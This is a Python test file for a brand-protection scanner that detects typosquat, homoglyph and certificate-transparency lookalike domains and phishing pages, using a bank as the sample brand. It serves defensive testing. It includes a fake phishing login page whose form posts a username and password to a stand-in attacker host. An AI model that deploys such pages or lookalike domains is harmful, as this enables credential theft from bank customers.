"""Exposure collectors with offline fakes (DNS, CT, HTTP), and end-to-end into findings."""

import uuid
from datetime import UTC, datetime

import idna

from koopa.collectors import CollectorContext, registry
from koopa.collectors.runner import build_context
from koopa.core.models.enums import EntityType, Module
from koopa.db import tenant_session
from koopa.modules.exposure.collectors import (
    CTStreamCollector,
    PageCheckCollector,
    TyposquatCollector,
)
from koopa.modules.exposure.ct import CTEntry, FakeCTSource, LRUSet, parse_certstream
from koopa.modules.exposure.page import FakeFetcher
from koopa.modules.exposure.resolver import DnsResult, FakeResolver, resolve_many

DOMAIN_ID = str(uuid.uuid4())
BRAND_ID = str(uuid.uuid4())
ASSETS = [
    {"id": DOMAIN_ID, "type": "domain", "value": "meezanbank.com", "criticality": 5},
    {
        "id": BRAND_ID,
        "type": "brand",
        "value": "Meezan Bank",
        "attributes": {"aliases": ["Meezan"]},
        "criticality": 5,
    },
    {"id": str(uuid.uuid4()), "type": "domain", "value": "meezanbank.com.pk", "criticality": 4},
]
CYR = idna.encode("meezаnbank.com").decode()  # Cyrillic а

ZONES = {
    "meezanbnak.com": {"A": ["198.51.100.7"], "MX": ["mx.meezanbnak.com"], "NS": ["ns1.host.net"]},
    CYR: {"A": ["198.51.100.8"], "AAAA": ["2001:db8::8"]},
    "meezanbank-login.com": {"A": ["198.51.100.9"]},
    "meezanbank.net": {"NS": ["ns1.sedoparking.com"]},
    "meezanbank.com.pk": {"A": ["203.0.113.1"]},  # official: must not be reported
}


def ctx(config=None, assets=ASSETS):
    return CollectorContext(tenant_id=uuid.uuid4(), assets=assets, config=config or {})


async def collect(collector, context):
    return [e async for e in collector.run(context)]


def test_collectors_registered():
    reg = registry()
    assert reg["exposure.typosquat"].schedule and reg["exposure.page-check"].schedule
    # CT defaults to scheduled polling (auto → crt.sh when certstream is down).
    assert reg["exposure.ct-stream"].schedule
    assert all(reg[n].module == Module.BRAND for n in reg if n.startswith("exposure."))


async def test_fake_resolver_and_resolve_many():
    r = FakeResolver(ZONES)
    out = [x async for x in resolve_many(r, ["meezanbnak.com", "nope.example", CYR], 2)]
    assert [x.domain for x in out] == ["meezanbnak.com", "nope.example", CYR]
    assert out[0].registered and out[0].live and out[0].mx == ["mx.meezanbnak.com"]
    assert out[1].status == "nxdomain" and not out[1].registered
    parked = await r.resolve("meezanbank.net")
    assert parked.registered and parked.parked and not parked.live

    class Boom:
        async def resolve(self, d):
            raise RuntimeError("x")

    [err] = [x async for x in resolve_many(Boom(), ["a.com"])]
    assert err.status == "error" and not err.registered


async def test_typosquat_collector_events():
    resolver = FakeResolver(ZONES)
    collector = TyposquatCollector(resolver)
    events = await collect(collector, ctx({"domains": ["meezanbank.com"]}))
    by_domain = {e.observables[0].value: e for e in events}
    assert set(by_domain) == {"meezanbnak.com", CYR, "meezanbank-login.com", "meezanbank.net"}
    assert collector.stats["registered"] == 4 and collector.stats["candidates"] > 400

    e = by_domain["meezanbnak.com"]
    assert e.source == "exposure.typosquat" and e.module == Module.BRAND
    assert e.category == "lookalike-domain"
    assert e.signals == {"live": True, "mx_configured": True}
    assert e.evidence["permutation"]["type"] == "transposition"
    assert e.evidence["dns"]["MX"] == ["mx.meezanbnak.com"]
    assert [o.type for o in e.observables] == [EntityType.DOMAIN, EntityType.IPV4]
    assert [(r.source, r.target, r.type) for r in e.relations] == [(0, 1, "resolves-to")]
    assert e.asset_id is None  # the core matcher recognises it on its own

    h = by_domain[CYR]
    assert h.evidence["permutation"] == {
        "type": "homoglyph",
        "original_domain": "meezanbank.com",
        "unicode": "meezаnbank.com",
    }
    assert [o.type for o in h.observables] == [EntityType.DOMAIN, EntityType.IPV4, EntityType.IPV6]
    assert by_domain["meezanbank.net"].signals == {"parked": True}
    # the tenant's own .com.pk domain is never reported
    assert "meezanbank.com.pk" not in by_domain


async def test_typosquat_short_brand_gets_asset_hint_and_scans_all_domains():
    aid = str(uuid.uuid4())
    assets = [{"id": aid, "type": "domain", "value": "hbl.com", "criticality": 5}]
    resolver = FakeResolver({"hbl.pk": {"A": ["192.0.2.1"]}, "hlb.com": {"A": ["192.0.2.2"]}})
    events = await collect(TyposquatCollector(resolver), ctx(assets=assets))
    got = {e.observables[0].value: e for e in events}
    assert set(got) == {"hbl.pk", "hlb.com"}
    assert got["hlb.com"].asset_id == uuid.UUID(aid)  # too short for edit-distance matching
    assert got["hbl.pk"].asset_id is None  # tld-swap: matched by the core


async def test_typosquat_config_bounds_and_exclusions():
    resolver = FakeResolver(ZONES)
    cfg = {"max_candidates": 30, "fuzzers": ["tld-swap"], "tlds": ["net", "org"]}
    events = await collect(TyposquatCollector(resolver), ctx(cfg))
    assert [e.observables[0].value for e in events] == ["meezanbank.net"]
    assert len(resolver.queries) <= 4  # 2 tlds x 2 official domains
    cfg["exclude_domains"] = ["meezanbank.net"]
    assert await collect(TyposquatCollector(FakeResolver(ZONES)), ctx(cfg)) == []


CERTSTREAM_MSG = {
    "message_type": "certificate_update",
    "data": {
        "update_type": "X509LogEntry",
        "cert_index": 1,
        "seen": 1764633600.0,
        "source": {"name": "Google 'Argon2026' log", "url": "ct.googleapis.com/logs/argon2026/"},
        "leaf_cert": {
            "all_domains": ["*.meezan-secure-login.top", "meezan-secure-login.top"],
            "fingerprint": "AA:BB:CC:DD:EE:FF:00:11:22:33:44:55:66:77:88:99:AA:BB:CC:DD",
            "sha256": "ab" * 32,
            "not_before": 1764547200,
            "not_after": 1772323200,
            "issuer": {"O": "Let's Encrypt", "CN": "R11"},
        },
    },
}


def test_parse_certstream():
    e = parse_certstream(CERTSTREAM_MSG)
    assert e.fingerprint == "ab" * 32 and e.issuer == "Let's Encrypt"
    assert e.not_before == datetime(2025, 12, 1, tzinfo=UTC)
    assert parse_certstream({"message_type": "heartbeat"}) is None
    assert parse_certstream("not json") is None
    lru = LRUSet(2)
    assert lru.add("a") and not lru.add("a") and lru.add("b") and lru.add("c") and lru.add("a")


async def test_ct_stream_collector_filters_brand_names():
    entries = [
        CERTSTREAM_MSG,
        {"message_type": "heartbeat"},
        CTEntry(domains=["shop.example.org", "www.unrelated.net"], fingerprint="cd" * 32),
        CTEntry(domains=["www.meezanbank.com", "meezanbank.com.pk"], fingerprint="ef" * 32),
        CTEntry(domains=["meezanbnak.com", CYR], fingerprint="12" * 20, issuer="ZeroSSL"),
        CTEntry(domains=["meezan-secure-login.top"], fingerprint="34" * 32),  # duplicate host
    ]
    collector = CTStreamCollector(FakeCTSource(entries))
    events = await collect(collector, ctx())
    hosts = [e.observables[0].value for e in events]
    assert hosts == ["meezan-secure-login.top", "meezanbnak.com", CYR]
    assert collector.stats["certificates"] == 5

    first = events[0]
    assert first.source == "exposure.ct-stream" and first.category == "lookalike-domain"
    assert first.signals["valid_tls"] is True and first.signals["created_at"].startswith(
        "2025-12-01"
    )
    assert first.observables[1].type == EntityType.CERT
    assert first.observables[1].value == "ab" * 32
    assert first.observables[1].attributes["issuer"] == "Let's Encrypt"
    assert [(r.source, r.target) for r in first.relations] == [(1, 0)]
    assert first.evidence["ct"]["log"].startswith("Google")
    assert first.evidence["ct_match"]["kind"] == "combosquat"
    assert events[1].evidence["ct_match"]["kind"] == "typosquat"
    assert events[2].evidence["ct_match"]["kind"] == "homoglyph"


async def test_ct_stream_without_brand_terms_does_nothing():
    src = FakeCTSource([CERTSTREAM_MSG])
    assert await collect(CTStreamCollector(src), ctx(assets=[])) == []


PHISH = """<html><head><title>Meezan Bank Login</title></head><body>
<form action="https://drop.evil.top/p.php" method="post">
<input name="user"><input type="password" name="pass"></form></body></html>"""


def page_fetcher():
    return FakeFetcher(
        {
            "https://meezan-verify.top/": PHISH,
            "http://meezanbnak.com/": "<html><title>For sale</title>This domain is for sale</html>",
            "https://meezanbank.com/": "<html><title>Meezan Bank</title></html>",
        }
    )


async def test_page_check_collector_from_config():
    f = page_fetcher()
    collector = PageCheckCollector(f)
    cfg = {"domains": ["meezan-verify.top", "meezanbnak.com", "down.example", "meezanbank.com"]}
    events = await collect(collector, ctx(cfg))
    assert len(events) == 2
    by_cat = {e.category: e for e in events}
    e = by_cat["phishing-site"]
    assert e.source == "exposure.page-check"
    assert e.observables[0].type == EntityType.URL
    assert e.observables[0].value == "https://meezan-verify.top/"
    assert e.signals["credential_harvesting"] and e.signals["has_login_form"]
    assert e.evidence["candidate"] == "meezan-verify.top"
    parked = by_cat["parked-domain"]
    assert parked.signals.get("parked")
    assert collector.stats == {
        "candidates": 3,
        "live": 2,
        "phishing": 1,
        "parked": 1,
    }  # official skipped
    assert "https://meezanbank.com/" in f.requests  # official site profiled for comparison


# ---------------------------------------------------------------- end-to-end (database)

API_ASSETS = [
    {"type": "domain", "value": "meezanbank.com", "criticality": 5},
    {"type": "brand", "value": "Meezan Bank", "attributes": {"aliases": ["Meezan"]}},
]


async def add_assets(client):
    for a in API_ASSETS:
        assert (await client.post("/v1/assets", json=a)).status_code == 201


async def test_permutations_become_findings_end_to_end(client):
    await add_assets(client)
    context = await build_context(client.tenant_id, {"fuzzers": ["transposition", "homoglyph"]})
    events = await collect(TyposquatCollector(FakeResolver(ZONES)), context)
    assert {e.observables[0].value for e in events} == {"meezanbnak.com", CYR}
    r = await client.post("/v1/events?mode=sync", json=[e.model_dump(mode="json") for e in events])
    results = r.json()
    assert r.status_code == 202 and all(x["accepted"] and x["created"] for x in results)
    page = (await client.get("/v1/findings?q=meezanbnak")).json()
    assert page["total"] == 1
    f = (await client.get(f"/v1/findings/{page['items'][0]['id']}")).json()
    assert f["category"] == "lookalike-domain" and f["module"] == "brand"
    assert f["match"]["kind"] == "typosquat"
    assert f["evidence"]["permutation"]["type"] == "transposition"
    assert f["risk_factors"]["signals"] == {"live": 0.15, "mx_configured": 0.08}
    assert sorted(e["type"] for e in f["entities"]) == ["domain-name", "ipv4-addr"]


async def test_page_check_reads_open_lookalike_findings(client):
    from koopa.core.pipeline.processor import process_event

    await add_assets(client)
    context = await build_context(client.tenant_id, {"fuzzers": ["dictionary"]})
    zones = {"meezanbank-login.com": {"A": ["198.51.100.9"]}, **ZONES}
    events = await collect(TyposquatCollector(FakeResolver(zones)), context)
    async with tenant_session(client.tenant_id) as s:
        for e in events:
            assert (await process_event(s, client.tenant_id, e)).accepted

    found = await PageCheckCollector.open_lookalikes(client.tenant_id, 10)
    assert "meezanbank-login.com" in found

    f = FakeFetcher({"https://meezanbank-login.com/": PHISH})
    collector = PageCheckCollector(f)
    context = await build_context(client.tenant_id, {"fetch_official": False})
    out = await collect(collector, context)
    assert [e.observables[0].value for e in out] == ["https://meezanbank-login.com/"]
    async with tenant_session(client.tenant_id) as s:
        res = await process_event(s, client.tenant_id, out[0])
    assert res.accepted and res.severity in ("high", "critical")


async def test_ct_event_becomes_finding(client):
    await add_assets(client)
    context = await build_context(client.tenant_id)
    [event] = await collect(CTStreamCollector(FakeCTSource([CERTSTREAM_MSG])), context)
    [res] = (await client.post("/v1/events?mode=sync", json=[event.model_dump(mode="json")])).json()
    assert res["accepted"], res
    f = (await client.get(f"/v1/findings/{res['finding_id']}")).json()
    assert "x509-certificate" in {e["type"] for e in f["entities"]}
    assert "valid_tls" in f["risk_factors"]["signals"]


def test_dns_result_records():
    r = DnsResult("x.com", a=["1.2.3.4"], ns=["a.parkingcrew.net"])
    assert r.records() == {"A": ["1.2.3.4"], "AAAA": [], "MX": [], "NS": ["a.parkingcrew.net"]}
    assert r.parked and r.live
